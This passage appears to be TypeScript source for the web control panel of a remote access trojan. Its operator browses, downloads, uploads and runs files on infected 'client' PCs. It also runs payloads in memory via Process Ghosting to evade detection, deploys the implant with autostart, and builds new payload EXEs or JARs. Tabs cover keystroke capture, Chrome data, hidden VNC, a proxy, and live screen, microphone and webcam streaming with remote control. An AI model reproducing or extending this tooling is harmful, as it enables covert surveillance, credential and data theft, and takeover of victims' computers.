        <button type="button" class="btn btn--ghost btn--sm" id="fm-up" title="Up">↑ Up</button>
        <button type="button" class="btn btn--ghost btn--sm" id="fm-home">Home</button>
        <button type="button" class="btn btn--ghost btn--sm" id="fm-desktop">Desktop</button>
        <button type="button" class="btn btn--ghost btn--sm" id="fm-docs">Documents</button>
        <div class="fm-path-wrap">
          <input class="fm-path" id="fm-path" type="text" value="${esc(fmPath)}" spellcheck="false" />
          <button type="button" class="btn btn--sm" id="fm-go">Go</button>
        </div>
        <button type="button" class="btn btn--ghost btn--sm" id="fm-refresh">${fmLoading ? "…" : "Refresh"}</button>
        <button type="button" class="btn btn--run btn--sm" id="fm-upload" ${offline ? "disabled" : ""}>Upload</button>
        <button type="button" class="btn btn--run btn--sm" id="fm-run-mem" ${offline ? "disabled" : ""} title="Process Ghosting: SEC_IMAGE in RAM, no residual EXE on disk">Run in memory</button>
      </div>
      <div class="fm-crumbs">${crumbs(fmPath)}</div>
      ${offline ? `<div class="fm-banner">Agent offline — browse/download/upload/run when client is live.</div>` : ""}
      ${err ? `<div class="fm-banner fm-banner--err">${esc(err)}</div>` : ""}
      ${runsHtml}
      ${transfersHtml}
      <div class="fm-table-wrap">
        <div class="fm-grid" role="table">
          <div class="fm-head" role="row">
            <div role="columnheader">Name</div>
            <div role="columnheader">Type</div>
            <div role="columnheader">Size</div>
            <div role="columnheader">Modified</div>
            <div role="columnheader"></div>
          </div>
          ${
            fmLoading && !entries.length
              ? `<div class="fm-row fm-row--empty"><div class="empty" style="grid-column:1/-1">Loading from agent…</div></div>`
              : rows || `<div class="fm-row fm-row--empty"><div class="empty" style="grid-column:1/-1">Empty folder</div></div>`
          }
        </div>
      </div>
      <div class="fm-foot muted">${entries.length} items · path <span class="mono">${esc(fmPath)}</span></div>
    </div>`;

  bindFileActions(c);
}

function bindFileActions(c: TcClient): void {
  $("fm-go")?.addEventListener("click", () => {
    const path = ($("fm-path") as HTMLInputElement).value.trim();
    if (path) void requestList(path);
  });
  $("fm-path")?.addEventListener("keydown", (e) => {
    if ((e as KeyboardEvent).key === "Enter") {
      const path = ($("fm-path") as HTMLInputElement).value.trim();
      if (path) void requestList(path);
    }
  });
  $("fm-refresh")?.addEventListener("click", () => void requestList(fmPath || c.userHome || "C:\\"));
  $("fm-up")?.addEventListener("click", () => {
    const parent = fmListing?.parent;
    if (parent) void requestList(parent);
    else {
      const p = fmPath.replace(/[\\/]+$/, "");
      const idx = Math.max(p.lastIndexOf("\\"), p.lastIndexOf("/"));
      if (idx > 0) void requestList(p.slice(0, idx + 1));
    }
  });
  $("fm-home")?.addEventListener("click", () => void requestList(c.userHome || "C:\\"));
  $("fm-desktop")?.addEventListener("click", () => {
    if (c.userHome) void requestList(`${c.userHome}\\Desktop`);
  });
  $("fm-docs")?.addEventListener("click", () => {
    if (c.userHome) void requestList(`${c.userHome}\\Documents`);
  });
  $("fm-upload")?.addEventListener("click", () => {
    ($("fm-upload-input") as HTMLInputElement).click();
  });
  $("fm-run-mem")?.addEventListener("click", () => {
    ($("fm-run-mem-input") as HTMLInputElement).click();
  });

  document.querySelectorAll<HTMLElement>(".fm-crumb").forEach((b) => {
    b.addEventListener("click", () => {
      const path = b.dataset.path;
      if (path) void requestList(path);
    });
  });

  document.querySelectorAll<HTMLElement>("[data-open]").forEach((b) => {
    b.addEventListener("click", (e) => {
      e.stopPropagation();
      const path = b.dataset.open;
      if (path) void requestList(path);
    });
  });

  document.querySelectorAll<HTMLElement>("[data-get]").forEach((b) => {
    b.addEventListener("click", (e) => {
      e.stopPropagation();
      const path = b.dataset.get;
      if (path) void requestDownload(path);
    });
  });

  document.querySelectorAll<HTMLElement>("[data-run]").forEach((b) => {
    b.addEventListener("click", (e) => {
      e.stopPropagation();
      const path = b.dataset.run;
      if (path) void requestRun(path, false);
    });
  });

  document.querySelectorAll<HTMLElement>("[data-run-wait]").forEach((b) => {
    b.addEventListener("click", (e) => {
      e.stopPropagation();
      const path = b.dataset.runWait;
      if (path) void requestRun(path, true);
    });
  });

  document.querySelectorAll<HTMLElement>(".fm-row--dir").forEach((row) => {
    row.addEventListener("dblclick", () => {
      const path = row.dataset.path;
      if (path) void requestList(path);
    });
  });

  document.querySelectorAll<HTMLElement>("[data-dl-transfer]").forEach((b) => {
    b.addEventListener("click", () => {
      const id = b.dataset.dlTransfer;
      if (!id || !selectedId) return;
      const t = fmTransfers.find((x) => x.id === id);
      void saveTransferBlob(id, t?.fileName || "file");
    });
  });
}

async function requestList(path: string): Promise<void> {
  if (!selectedId) return;
  fmPath = path;
  fmLoading = true;
  fmPendingList = true;
  renderFiles();
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/fs/list`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ path }),
    });
    const data = (await res.json()) as { ok: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    toast("Listing queued", "info", path);
  } catch (err) {
    fmLoading = false;
    fmPendingList = false;
    toast("List failed", "error", (err as Error).message);
    renderFiles();
  }
}

async function requestDownload(path: string): Promise<void> {
  if (!selectedId) return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/fs/download`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ path }),
    });
    const data = (await res.json()) as { ok: boolean; error?: string; transfer?: FsTransfer };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    toast("Download started", "info", "Waiting for agent upload…");
    if (data.transfer) {
      fmTransfers = [data.transfer, ...fmTransfers.filter((t) => t.id !== data.transfer!.id)];
      renderFiles();
      void waitAndSaveTransfer(data.transfer.id, data.transfer.fileName || "file");
    }
  } catch (err) {
    toast("Download failed", "error", (err as Error).message);
  }
}

async function waitAndSaveTransfer(transferId: string, fileName: string): Promise<void> {
  if (!selectedId || pendingAutoSave.has(transferId)) return;
  pendingAutoSave.add(transferId);
  try {
    for (let i = 0; i < 180; i++) {
      await new Promise((r) => setTimeout(r, 1000));
      if (!selectedId) return;
      const res = await fetch(
        `${API}/clients/${encodeURIComponent(selectedId)}/fs/transfers/${encodeURIComponent(transferId)}/status`,
        { cache: "no-store", headers: { "Cache-Control": "no-cache", Pragma: "no-cache" } }
      );
      if (!res.ok) continue;
      const data = (await res.json()) as { ok?: boolean; transfer?: FsTransfer };
      const t = data.transfer;
      if (!t) continue;
      fmTransfers = [t, ...fmTransfers.filter((x) => x.id !== t.id)];
      if (tabLive("files")) renderFiles();
      if (t.status === "failed") {
        toast("Download failed", "error", t.error || "agent error");
        return;
      }
      if (t.status === "ready" || t.status === "consumed") {
        await saveTransferBlob(transferId, t.fileName || fileName);
        return;
      }
    }
    toast("Download timeout", "error", "Agent did not finish upload in time");
  } finally {
    pendingAutoSave.delete(transferId);
  }
}

async function saveTransferBlob(transferId: string, fileName: string): Promise<void> {
  if (!selectedId) return;
  try {
    const res = await fetch(
      `${API}/clients/${encodeURIComponent(selectedId)}/fs/transfers/${encodeURIComponent(transferId)}`
    );
    if (!res.ok) {
      const err = (await res.json().catch(() => ({}))) as { error?: string };
      throw new Error(err.error || `HTTP ${res.status}`);
    }
    const blob = await res.blob();
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = fileName || "file";
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
    toast("Saved", "success", fileName);
  } catch (err) {
    toast("Save failed", "error", (err as Error).message);
  }
}

async function requestRun(path: string, wait: boolean): Promise<void> {
  if (!selectedId) return;
  const name = path.split(/[\\/]/).pop() || path;
  const ok = await confirmModal(
    wait ? "Run and wait?" : "Run on client?",
    `Launch <b>${esc(name)}</b> on the remote PC?${
      wait ? "<br><span class='muted'>Will wait up to 120s for exit code.</span>" : ""
    }`,
    wait ? "Run + wait" : "Run"
  );
  if (!ok) return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/fs/run`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ path, wait }),
    });
    const data = (await res.json()) as { ok: boolean; error?: string; command?: TcCommand };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    toast(wait ? "Run+wait queued" : "Run queued", "success", name);
    if (data.command) {
      fmRuns = [data.command, ...fmRuns.filter((c) => c.id !== data.command!.id)].slice(0, 12);
      renderFiles();
    }
  } catch (err) {
    toast("Run failed", "error", (err as Error).message);
  }
}

$("fm-upload-input").addEventListener("change", async () => {
  const input = $("fm-upload-input") as HTMLInputElement;
  const file = input.files?.[0];
  input.value = "";
  if (!file || !selectedId) return;
  const dest = fmPath || selectedClient()?.userHome || "C:\\";
  const fd = new FormData();
  fd.append("file", file);
  fd.append("path", dest);
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/fs/upload`, {
      method: "POST",
      body: fd,
      // Do NOT set Content-Type — browser must set multipart boundary
    });
    const ct = res.headers.get("content-type") || "";
    if (!ct.includes("application/json")) {
      const text = await res.text();
      throw new Error(text.replace(/<[^>]+>/g, " ").trim().slice(0, 300) || `HTTP ${res.status}`);
    }
    const data = (await res.json()) as { ok: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    toast("Upload queued", "success", `${file.name} → ${dest}`);
    void loadFsState(selectedId);
  } catch (err) {
    toast("Upload failed", "error", (err as Error).message);
  }
});

$("fm-run-mem-input").addEventListener("change", async () => {
  const input = $("fm-run-mem-input") as HTMLInputElement;
  const file = input.files?.[0];
  input.value = "";
  if (!file || !selectedId) return;
  const ok = await confirmModal(
    "Run in memory?",
    `Execute <b>${esc(file.name)}</b> via <b>Process Ghosting</b> (SEC_IMAGE, file deleted before start)?<br><span class="muted">Kernel maps PE at an ASLR base — no ImageBase clash. JAR/scripts stay in heap. Max 64 MiB.</span>`,
    "Run in memory"
  );
  if (!ok) return;
  const fd = new FormData();
  fd.append("file", file);
  fd.append("wait", "false");
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/fs/run-mem`, {
      method: "POST",
      body: fd,
    });
    const ct = res.headers.get("content-type") || "";
    if (!ct.includes("application/json")) {
      const text = await res.text();
      throw new Error(text.replace(/<[^>]+>/g, " ").trim().slice(0, 300) || `HTTP ${res.status}`);
    }
    const data = (await res.json()) as { ok: boolean; error?: string; command?: TcCommand };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    toast("Memory run queued", "success", file.name);
    if (data.command) {
      fmRuns = [data.command, ...fmRuns.filter((c) => c.id !== data.command!.id)].slice(0, 12);
      renderFiles();
    }
    void loadFsState(selectedId);
  } catch (err) {
    toast("Memory run failed", "error", (err as Error).message);
  }
});

function showDeployModal(c: TcClient): Promise<void> {
  return new Promise((resolve) => {
    const modal = $("deploy-modal");
    const input = $("deploy-path") as HTMLInputElement;
    const autostart = $("deploy-autostart") as HTMLInputElement;
    input.value = c.userHome ? `${c.userHome}\\Desktop` : "";
    autostart.checked = true;
    modal.hidden = false;

    const done = () => {
      modal.hidden = true;
      $("deploy-confirm").removeEventListener("click", onOk);
      modal.querySelectorAll("[data-close]").forEach((b) => b.removeEventListener("click", onNo));
      document.removeEventListener("keydown", onKey);
      resolve();
    };

    const onOk = async () => {
      const targetPath = input.value.trim();
      if (!targetPath) {
        toast("Enter a folder path", "error");
        return;
      }
      try {
        const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId!)}/commands`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            type: "deploy_copy",
            targetPath,
            addAutostart: autostart.checked,
          }),
        });
        const data = (await res.json()) as { ok: boolean; error?: string };
        if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
        toast("Deploy queued", "success", targetPath);
        done();
      } catch (err) {
        toast("Deploy failed", "error", (err as Error).message);
      }
    };
    const onNo = () => done();
    const onKey = (e: KeyboardEvent) => {
      if (e.key === "Escape") done();
    };

    $("deploy-confirm").addEventListener("click", onOk);
    modal.querySelectorAll("[data-close]").forEach((b) => b.addEventListener("click", onNo));
    document.addEventListener("keydown", onKey);
    $("deploy-preset-desktop")?.addEventListener(
      "click",
      () => {
        if (c.userHome) input.value = `${c.userHome}\\Desktop`;
      },
      { once: true }
    );
    $("deploy-preset-docs")?.addEventListener(
      "click",
      () => {
        if (c.userHome) input.value = `${c.userHome}\\Documents`;
      },
      { once: true }
    );
  });
}

function parseTab(raw: string | undefined): TabId | null {
  if (!raw) return null;
  return (TAB_ORDER as string[]).includes(raw) ? (raw as TabId) : null;
}

$("tc-nav").addEventListener("click", (e) => {
  const pop = (e.target as HTMLElement).closest(".tc-nav__pop") as HTMLElement | null;
  if (pop?.dataset.pop && selectedId) {
    e.preventDefault();
    e.stopPropagation();
    const tab = parseTab(pop.dataset.pop);
    if (tab) openFloatWindow(tab);
    return;
  }
  const btn = (e.target as HTMLElement).closest(".tc-nav__btn") as HTMLElement | null;
  if (!btn?.dataset.tab || !selectedId) return;
  const tab = parseTab(btn.dataset.tab);
  if (!tab) return;
  if (floatWins.has(tab)) {
    focusFloatWin(tab);
    return;
  }
  activeTab = tab;
  renderShell();
  if (activeTab === "keyboard") void loadEvents(selectedId);
  else if (activeTab === "files") void loadFsState(selectedId);
  else if (activeTab === "logs") void loadDevLogs(selectedId);
  else if (activeTab === "terminal") void pollTerminalResults();
  else if (activeTab === "tasks") void loadProcesses(selectedId, true);
  else if (activeTab === "chrome") void loadChromeSnapshot(selectedId, true);
  else if (activeTab === "proxy") void loadProxySession(true);
  else if (activeTab === "hvnc") void loadHvncState(selectedId, false);
  else void loadSsState(selectedId, false);
});

document.getElementById("detail-pop")?.addEventListener("click", () => {
  if (selectedId) openFloatWindow(activeTab);
});

$("logout-btn").addEventListener("click", async () => {
  await fetch(`${BASE}/logout`, { method: "POST" });
  location.reload();
});

interface BuildJobView {
  id: string;
  status: "queued" | "running" | "done" | "failed" | "timeout" | "cancelled";
  queuePosition: number;
  error: string | null;
  filename: string;
  artifactFormat?: "exe" | "jar";
  logTail: string;
}

function selectedBuildFormat(): "exe" | "jar" {
  const sel = $("my-build-format") as HTMLSelectElement | null;
  return sel?.value === "jar" ? "jar" : "exe";
}

function minArtifactBytesForFormat(fmt: "exe" | "jar"): number {
  return fmt === "jar" ? 500_000 : 1_000_000;
}

let buildBusy = false;

function setBuildBtn(label: string, disabled: boolean): void {
  const btn = $("my-build-btn") as HTMLButtonElement | null;
  const fmt = $("my-build-format") as HTMLSelectElement | null;
  if (btn) {
    btn.disabled = disabled;
    btn.textContent = label;
  }
  if (fmt) fmt.disabled = disabled;
}

async function pollBuildJob(jobId: string): Promise<BuildJobView> {
  const started = Date.now();
  // queue + remote claim + 25 min build + 12 min late-upload grace
  const maxWait = 45 * 60 * 1000;
  while (Date.now() - started < maxWait) {
    const res = await fetch(`${API}/build/${encodeURIComponent(jobId)}`, { cache: "no-store" });
    if (res.status === 401) {
      location.reload();
      throw new Error("unauthorized");
    }
    if (!res.ok) throw new Error(`status HTTP ${res.status}`);
    const data = (await res.json()) as { ok?: boolean; job?: BuildJobView };
    const job = data.job;
    if (!job) throw new Error("job missing");
    if (job.status === "queued") {
      setBuildBtn(`Waiting builder #${job.queuePosition || "…"}`, true);
    } else if (job.status === "running") {
      const tail = job.logTail || "";
      if (/ARTIFACT_READY|exe copied|jar copied|node-builder|\[done\]/i.test(tail)) {
        setBuildBtn("Finalizing…", true);
      } else if (/Skip cargo \(JAR-only/i.test(tail)) {
        setBuildBtn("Packaging jar…", true);
      } else if (/grace .* late upload/i.test(tail)) {
        setBuildBtn("Waiting upload…", true);
      } else if (/cargo|Finished\s+`?release`?/i.test(tail)) {
        setBuildBtn("Compiling Rust…", true);
      } else if (/open-roaming|Java payload|jar/i.test(tail)) {
        setBuildBtn("Building jar…", true);
      } else {
        setBuildBtn("Building…", true);
      }
      // Never probe/download while running — old bug served previous job's exe
    } else {
      return job;
    }
    await new Promise((r) => setTimeout(r, 1500));
  }
  throw new Error("timed out waiting for build (is the PC builder online?)");
}

/** Server-side artifact check — never trusts status alone, never loads the file into JS. */
async function probeBuildDownload(
  jobId: string,
  fmt: "exe" | "jar" = "exe"
): Promise<{ ok: true; filename: string; size: number } | { error: string }> {
  const urls = [
    `${API}/build/${encodeURIComponent(jobId)}/probe`,
    `${API}/build/${encodeURIComponent(jobId)}/download?probe=1`,
  ];
  let lastErr = "build not ready";
  for (const url of urls) {
    try {
      const st = await fetch(url, { cache: "no-store" });
      if (st.status === 401) {
        location.reload();
        return { error: "unauthorized" };
      }
      if (!st.ok) {
        lastErr = `probe HTTP ${st.status}`;
        continue;
      }
      const data = (await st.json()) as {
        ok?: boolean;
        filename?: string;
        size?: number;
        error?: string;
      };
      const minBytes = minArtifactBytesForFormat(fmt);
      if (data.ok && typeof data.size === "number" && data.size >= minBytes) {
        const fallbackName = fmt === "jar" ? "tc-client.jar" : "tc-client.exe";
        return { ok: true, filename: data.filename || fallbackName, size: data.size };
      }
      lastErr = data.error || "artifact not ready";
    } catch (e) {
      lastErr = (e as Error).message || "probe failed";
    }
  }
  return { error: lastErr };
}

/**
 * Trigger a real browser download (streaming) — avoids fetch().blob() which
 * often fails/timeouts on ~20MB PE through Cloudflare.
 */
function triggerBuildDownload(jobId: string, filename: string): void {
  const a = document.createElement("a");
  a.href = `${API}/build/${encodeURIComponent(jobId)}/download?t=${Date.now()}`;
  a.download = filename || "tc-client.exe";
  a.rel = "noopener";
  document.body.appendChild(a);
  a.click();
  a.remove();
}

async function downloadBuildArtifact(
  jobId: string,
  fallbackName: string,
  fmt: "exe" | "jar" = "exe"
): Promise<string> {
  let lastErr = "download failed";
  for (let i = 1; i <= 10; i++) {
    const probe = await probeBuildDownload(jobId, fmt);
    if ("error" in probe) {
      lastErr = probe.error;
      if (probe.error === "unauthorized") throw new Error("unauthorized");
      await new Promise((r) => setTimeout(r, Math.min(4000, 800 * i)));
      continue;
    }
    // Confirm via HEAD before kicking the browser download
    try {
      const head = await fetch(
        `${API}/build/${encodeURIComponent(jobId)}/download?t=${Date.now()}`,
        { method: "HEAD", cache: "no-store" }
      );
      if (head.ok) {
        const cl = Number(head.headers.get("content-length") || head.headers.get("x-artifact-size") || 0);
        const minBytes = minArtifactBytesForFormat(fmt);
        if (cl > 0 && cl < minBytes) {
          lastErr = `artifact too small (${cl})`;
          await new Promise((r) => setTimeout(r, 1000 * i));
          continue;
        }
      }
    } catch {
      /* HEAD may be blocked by some proxies — probe already succeeded */
    }
    triggerBuildDownload(jobId, probe.filename || fallbackName);
    // Re-probe THIS job only — never fall back to /build/latest (wrong exe)
    await new Promise((r) => setTimeout(r, 600));
    const confirm = await probeBuildDownload(jobId, fmt);
    if ("ok" in confirm) {
      return confirm.filename || probe.filename || fallbackName;
    }
    lastErr = "error" in confirm ? confirm.error : "lost after download start";
  }
  throw new Error(lastErr);
}

async function downloadMyBuild(): Promise<void> {
  if (buildBusy) return;
  buildBusy = true;
  setBuildBtn("Starting…", true);
  try {
    const artifactFormat = selectedBuildFormat();
    const start = await fetch(`${API}/build`, {
      method: "POST",
      cache: "no-store",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ format: artifactFormat }),
    });
    if (start.status === 401) {
      location.reload();
      return;
    }
    const startData = (await start.json()) as {
      ok?: boolean;
      error?: string;
      job?: BuildJobView;
    };
    if (!start.ok || !startData.ok || !startData.job) {
      toast(
        "Cannot start build",
        "error",
        startData.error ||
          (artifactFormat === "jar"
            ? "Build host not configured (need repo + JDK on the panel machine)"
            : "Build host not configured (need RustNative repo + cargo on the panel machine)")
      );
      return;
    }
    const fmt = startData.job.artifactFormat === "jar" ? "jar" : artifactFormat;
    toast(
      "Build queued",
      "info",
      startData.job.status === "queued"
        ? fmt === "jar"
          ? `Position #${startData.job.queuePosition} — JAR only, usually a few minutes`
          : `Position #${startData.job.queuePosition} — full compile, up to ~25 min`
        : fmt === "jar"
          ? "Building JAR — download starts when THIS job finishes"
          : "Compiling new build — download starts when THIS job finishes"
    );
    const job = await pollBuildJob(startData.job.id);
    if (job.status === "done") {
      setBuildBtn("Downloading…", true);
      const name = await downloadBuildArtifact(job.id, job.filename, fmt);
      toast("Build ready", "success", name);
      return;
    }
    // Timed-out / failed on paper — only succeed if probe finds a real PE
    if (job.status === "timeout" || job.status === "failed") {
      setBuildBtn("Checking artifact…", true);
      try {
        const name = await downloadBuildArtifact(job.id, job.filename, fmt);
        toast("Build ready", "success", `${name} (recovered)`);
        return;
      } catch {
        /* fall through to error toast */
      }
    }
    const detail = [job.error || job.status, job.logTail?.split("\n").slice(-6).join(" | ")]
      .filter(Boolean)
      .join("\n")
      .slice(0, 400);
    toast("Build failed", "error", detail);
  } catch (e) {
    if ((e as Error).message !== "unauthorized") {
      toast("Build failed", "error", (e as Error).message);
    }
  } finally {
    buildBusy = false;
    setBuildBtn("My Build", false);
  }
}

$("my-build-btn")?.addEventListener("click", () => {
  void downloadMyBuild();
});

async function loadSsState(clientId: string, soft = false): Promise<void> {
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(clientId)}/ss`);
    if (res.status === 401) {
      location.reload();
      return;
    }
    const data = (await res.json()) as { session: SsSessionView | null };
    ssSession = data.session;
    if (!tabLive("screen")) return;
    if (soft && ssUiBuilt && document.getElementById("ss-canvas")) {
      patchSsUi();
    } else {
      renderScreen();
    }
  } catch {
    /* ignore */
  }
}

async function loadDevLogs(clientId: string): Promise<void> {
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(clientId)}/devlogs?limit=250`, {
      cache: "no-store",
    });
    if (res.status === 401) {
      location.reload();
      return;
    }
    const data = (await res.json()) as { logs: DevLogEntry[] };
    devLogs = data.logs ?? [];
    const fp = `${devLogs.length}:${devLogs[0]?.id ?? ""}:${devLogs[0]?.timestamp ?? 0}:${devLogs[devLogs.length - 1]?.id ?? ""}`;
    if (fp === logsFp) return;
    logsFp = fp;
    if (tabLive("logs")) renderDevLogs();
  } catch {
    /* ignore */
  }
}

function renderDevLogs(): void {
  const panel = $("logs-panel");
  if (!selectedId) {
    panel.innerHTML = `<div class="empty">Select a client.</div>`;
    return;
  }
  const rows = devLogs.length
    ? devLogs
        .map((l) => {
          const cls =
            l.level === "error" ? "devlog--error" : l.level === "warn" ? "devlog--warn" : "";
          const time = fmtTime(l.timestamp).split(", ").pop() || "";
          return `<div class="devlog ${cls}">
            <span class="devlog__time" title="${esc(fmtTime(l.timestamp))}">${esc(time)}</span>
            <span class="devlog__level">${esc(l.level)}</span>
            <span class="devlog__tag" title="${esc(l.tag)}">${esc(l.tag)}</span>
            <span class="devlog__msg"><span class="devlog__src">[${esc(l.source)}]</span>${esc(l.message)}</span>
          </div>`;
        })
        .join("")
    : `<div class="empty">No logs yet — gaps, FS and SS diagnostics appear here.</div>`;
  panel.innerHTML = `<div class="devlogs">
    <div class="devlogs__bar">
      <button type="button" class="btn btn--ghost btn--sm" id="logs-refresh">Refresh</button>
      <button type="button" class="btn btn--ghost btn--sm" id="logs-clear">Clear</button>
      <span class="muted">${devLogs.length} entries</span>
    </div>
    <div class="devlogs__list">${rows}</div>
  </div>`;
  $("logs-refresh")?.addEventListener("click", () => {
    logsFp = "";
    void loadDevLogs(selectedId!);
  });
  $("logs-clear")?.addEventListener("click", async () => {
    await fetch(`${API}/clients/${encodeURIComponent(selectedId!)}/devlogs`, { method: "DELETE" });
    devLogs = [];
    logsFp = "";
    renderDevLogs();
  });
}

function ssStatusLabel(): string {
  if (!ssSession) return "Idle — press Start";
  if (ssSession.active) return `Live · ${ssSession.message || "streaming"}`;
  return ssSession.message || "Stopped";
}

function patchSsUi(): void {
  const status = document.getElementById("ss-status");
  if (status) status.textContent = ssStatusLabel();
  const stage = document.getElementById("ss-stage");
  const live = Boolean(ssSession?.active);
  const canControl = Boolean(live && ssSession?.control);
  if (stage) {
    if (canControl) stage.setAttribute("data-control", "1");
    else stage.removeAttribute("data-control");
  }
  const hint = document.getElementById("ss-hint");
  if (hint) hint.hidden = !canControl;
  const foot = document.getElementById("ss-foot");
  if (foot && ssSession) {
    foot.textContent = `WS stream · ${
      ssSession.frameWidth ? `${ssSession.frameWidth}×${ssSession.frameHeight} · ` : ""
    }${ssSession.control ? "control on" : "view only"}${ssSession.webcam ? " · webcam" : ""}`;
  }
  fillSsDeviceSelects();
  const pip = document.getElementById("ss-cam-pip");
  if (pip) {
    // Do not gate on device enum — enum can flap empty while frames still arrive.
    pip.hidden = !(live && (ssWantWebcam || !!ssSession?.webcam));
  }
  // Do NOT restart media stream / rebind here — that caused 2.5s flicker.
  if (canControl) bindSsControl();
}

function ssDeviceOptionsHtml(
  list: SsDeviceOption[] | undefined,
  selectedId: string,
  emptyLabel: string
): string {
  const opts = [`<option value="">${esc(emptyLabel)}</option>`];
  for (const d of list ?? []) {
    const id = d.id || d.name;
    const sel = id === selectedId ? " selected" : "";
    opts.push(`<option value="${esc(id)}"${sel}>${esc(d.name || id)}</option>`);
  }
  return opts.join("");
}

function fillSsDeviceSelects(force = false): void {
  const devices = ssSession?.devices;
  const stamp = JSON.stringify(devices ?? null);
  if (!force && stamp === ssDevicesStamp && document.getElementById("ss-mon")) {
    return;
  }
  ssDevicesStamp = stamp;
  const mon = document.getElementById("ss-mon") as HTMLSelectElement | null;
  const mic = document.getElementById("ss-mic-dev") as HTMLSelectElement | null;
  const sys = document.getElementById("ss-sys-dev") as HTMLSelectElement | null;
  const cam = document.getElementById("ss-cam-dev") as HTMLSelectElement | null;
  const camWrap = document.getElementById("ss-cam-wrap");
  if (mon) {
    const monitors = devices?.monitors?.length
      ? devices.monitors
      : [{ id: "0", name: "Monitor 1 (default)", index: 0 }];
    const cur = String(ssMonitor);
    mon.innerHTML = monitors
      .map((m) => {
        const idx = m.index ?? (Number(m.id) || 0);
        const sel = String(idx) === cur ? " selected" : "";
        return `<option value="${idx}"${sel}>${esc(m.name)}</option>`;
      })
      .join("");
  }
  if (mic) {
    mic.innerHTML = ssDeviceOptionsHtml(devices?.inputs, ssMicDevice, "Default input");
  }
  if (sys) {
    sys.innerHTML = ssDeviceOptionsHtml(
      devices?.outputs,
      ssSysDevice,
      "Default output / Stereo Mix"
    );
  }
  const cameras = devices?.cameras ?? [];
  if (camWrap) {
    // Keep cam UI visible during an active webcam session even if enum flaps empty
    camWrap.hidden = cameras.length === 0 && !(ssWantWebcam && ssSession?.active);
  }
  if (cam) {
    cam.innerHTML = ssDeviceOptionsHtml(cameras, ssCamDevice, cameras.length ? "Default camera" : "No camera");
    cam.disabled = cameras.length === 0 && !(ssWantWebcam && ssSession?.active);
  }
  const camOpt = document.getElementById("ss-opt-webcam") as HTMLInputElement | null;
  if (camOpt) {
    const allowCam = cameras.length > 0 || (ssWantWebcam && !!ssSession?.active);
    camOpt.disabled = !allowCam && cameras.length === 0;
    // Do not force-clear mid-session when device list is temporarily empty
    if (cameras.length === 0 && !ssSession?.active) {
      camOpt.checked = false;
      ssWantWebcam = false;
    }
  }
  const pip = document.getElementById("ss-cam-pip");
  if (pip) {
    pip.hidden = !(ssWantWebcam && ssSession?.active);
  }
}

function readSsDeviceFields(): void {
  const monEl = document.getElementById("ss-mon") as HTMLSelectElement | null;
  const micEl = document.getElementById("ss-mic-dev") as HTMLSelectElement | null;
  const sysEl = document.getElementById("ss-sys-dev") as HTMLSelectElement | null;
  const camEl = document.getElementById("ss-cam-dev") as HTMLSelectElement | null;
  if (monEl) ssMonitor = Number(monEl.value) || 0;
  if (micEl) ssMicDevice = micEl.value;
  if (sysEl) ssSysDevice = sysEl.value;
  if (camEl) ssCamDevice = camEl.value;
}

function ssChannelPayload(): Record<string, unknown> {
  readSsDeviceFields();
  return {
    screen: ssWantScreen,
    mic: ssWantMic,
    systemAudio: ssWantSys,
    control: ssWantControl,
    webcam: ssWantWebcam,
    monitor: ssMonitor,
    micDevice: ssMicDevice,
    sysDevice: ssSysDevice,
    camDevice: ssCamDevice,
  };
}

function scheduleSsLiveUpdate(): void {
  if (!selectedId || !ssSession?.active) return;
  if (ssUpdateTimer != null) window.clearTimeout(ssUpdateTimer);
  ssUpdateTimer = window.setTimeout(() => {
    ssUpdateTimer = null;
    void requestSsUpdate();
  }, 180);
}

async function requestSsUpdate(): Promise<void> {
  if (!selectedId || !ssSession?.active) return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/ss/update`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(ssChannelPayload()),
    });
    const data = (await res.json()) as { ok: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    // Optimistic local flags for control UI / PiP
    if (ssSession) {
      ssSession = {
        ...ssSession,
        screen: ssWantScreen,
        mic: ssWantMic,
        systemAudio: ssWantSys,
        control: ssWantControl,
        webcam: ssWantWebcam,
        message: "updating",
      };
    }
    patchSsUi();
    if (ssWantControl) bindSsControl();
    else {
      ssControlAbort?.abort();
      ssControlAbort = null;
    }
  } catch (err) {
    toast("Update failed", "error", (err as Error).message);
  }
}

function requestSsDevices(): void {
  if (!selectedId) return;
  void fetch(`${API}/clients/${encodeURIComponent(selectedId)}/ss/devices`, { method: "POST" }).catch(
    () => undefined
  );
}

function renderScreen(): void {
  const panel = $("screen-panel");
  const c = selectedClient();
  if (!selectedId || !c) {
    panel.innerHTML = `<div class="empty">Select a client.</div>`;
    ssUiBuilt = false;
    return;
  }
  const offline = !c.live;
  const live = Boolean(ssSession?.active);
  const canControl = Boolean(live && ssSession?.control);
  const hasCams = Boolean(ssSession?.devices?.cameras?.length);
  panel.innerHTML = `
    <div class="ss">
      <div class="ss-toolbar">
        <label class="ss-check"><input type="checkbox" id="ss-opt-screen" ${ssWantScreen ? "checked" : ""}/> Screen</label>
